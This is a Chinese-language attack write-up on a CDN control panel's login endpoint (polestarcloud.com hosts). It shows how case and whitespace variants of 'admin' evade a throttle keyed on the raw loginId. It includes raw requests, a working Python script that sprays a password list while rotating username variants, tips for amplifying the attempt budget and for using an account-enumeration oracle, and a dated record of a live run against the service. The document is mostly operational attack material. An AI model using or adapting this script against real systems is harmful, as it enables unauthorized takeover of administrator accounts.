# 极星云 / pineapplecdn CDN 面板：登录节流键混淆 → 撞库防护绕过

## 结论
`POST /api/auth/login` 对账号做归一化查询（大小写不敏感、忽略首尾空格），但登录失败计数 / recaptcha 节流以**提交的原始 `loginId` 字符串**为键。
同一账号被锁进 recaptcha 后，换 `Admin` / `ADMIN` / `aDmin` / `"admin "` / `" admin"` 等变体仍命中同一账号，且每个变体各有一份独立失败预算 → 对同一管理员账号可做无上限的低速率口令喷洒。

## 前置条件
- HTTPS 443 可达（前置 Cloudflare），无需任何 Cookie / Authorization / 凭据
- JSON 通道，字段固定 `loginId` / `loginPwd`
- 已知目标账号名（同一接口有账号枚举 oracle，可先确认 `admin` 存在）
- 该节流状态跨域名共享（panel / console / api.polestarcloud.com 同一后端），约 5~10 分钟自动衰减

## 步骤与判据

### 0) 阴性对照（必做）
```
POST /api/auth/login HTTP/1.1
Host: panel.polestarcloud.com
Content-Type: application/json

{"loginId":"nosuchuser_zzz_777@example.com","loginPwd":"x"}
```
```
HTTP 200 {"msg":"Email does not exist, please enter again","code":403}
```
不存在账号不受任何节流影响 → 排除「按 IP / 域名全局封禁」。

### 1) 触发节流
对 `loginId=admin` 连续提交 5~6 次错误口令，间隔 ≥3s：
```
前几次  HTTP 200 {"msg":"Email and password does not match, please enter again","code":403}
第 5~6 次 HTTP 200 {"msg":"recaptcha","code":400}
```
此时对 `admin` 提交任何口令（包括正确口令）都过不去。

### 2) 绕过（核心）
```
POST /api/auth/login   {"loginId":"ADMIN","loginPwd":"wrongpw_9"}
POST /api/auth/login   {"loginId":" admin","loginPwd":"wrongpw_10"}
POST /api/auth/login   {"loginId":"admin ","loginPwd":"wrongpw_11"}
POST /api/auth/login   {"loginId":"aDmin","loginPwd":"wrongpw_12"}
```
全部返回：
```
HTTP 200 {"msg":"Email and password does not match, please enter again","code":403}
```
`does not match` = 账号命中、密码错。说明账号查询已归一，而节流键保留了原始字符串。

### 3) 喷雾脚本（变体轮换）
```python
import requests, time

BASE = "https://panel.polestarcloud.com/api/auth/login"
VARIANTS = ["admin","Admin","ADMIN","aDmin","adMin","admiN",
            " admin","admin ","Admin "," admin "]
cands = [l.strip() for l in open("pwd.txt") if l.strip()]

i = 0
for pwd in cands:
    u = VARIANTS[i % len(VARIANTS)]; i += 1
    r = requests.post(BASE, json={"loginId": u, "loginPwd": pwd}, timeout=15)
    try:
        j = r.json()
    except Exception:
        print("NON-JSON", r.status_code, r.text[:120]); time.sleep(10); continue
    msg = j.get("msg", "")
    if "recaptcha" in msg:
        print("RECAPTCHA on", repr(u), "-> 该变体预算耗尽，换下一个或等待衰减")
        time.sleep(60); continue
    if "does not match" in msg:
        print("tried", repr(u), pwd)
    elif "does not exist" in msg:
        print("MISS account", repr(u))
    else:
        print("UNKNOWN", repr(u), j)
    time.sleep(3)
```
判读：
- `does not match` → 账号存在、密码错，继续
- `does not exist` → 账号不存在
- `recaptcha` → 该变体预算耗尽；换未用过的变体，或等 5~10 分钟衰减后再来

### 4) 预算放大
`admin` 有 2^5 = 32 种大小写组合，再叠加首尾空格 / 制表符变体；每个变体独立约 5~6 次预算。状态自动衰减后可循环续跑，等效无上限。

## 反制 / 失败常见原因
- 换任何变体都立刻 `recaptcha` → 已修复为按归一化账号计数，本绕过失效。
- 连不存在账号也 `recaptcha` → 是按 IP / 域名全局封禁（WAF 层），本绕过不成立。
- 带 `g-recaptcha-response` / `recaptcha` / `captchaToken` / `captcha` / `loginCaptcha` 假值仍回 `recaptcha` → 靠假 token 绕不过，只能变体轮换。
- 字段名必须是 `loginId` / `loginPwd`；写成 `email` / `password` 会得到 `code:400` 必填提示。
- 本机配置代理时可能拿到代理页造成假 200，curl 加 `--noproxy '*'` 直连。
- 只有 `admin` 这类默认账号是已知常量；其余账号名先用账号枚举 oracle 拿。

## 实测记录（2026-11-08）
- 连续 5 次 `admin` 错口令后进入 `recaptcha`；同刻 `ADMIN` / `" admin"` / `"admin "` / `aDmin` 均回 `does not match`。
- 阴性对照 `nosuchuser_zzz_777@example.com` → `does not exist`，不受节流。
- 10 个变体轮换连续提交 47 条候选口令，全程无 `recaptcha`，0 命中（通道有效，词表未覆盖）。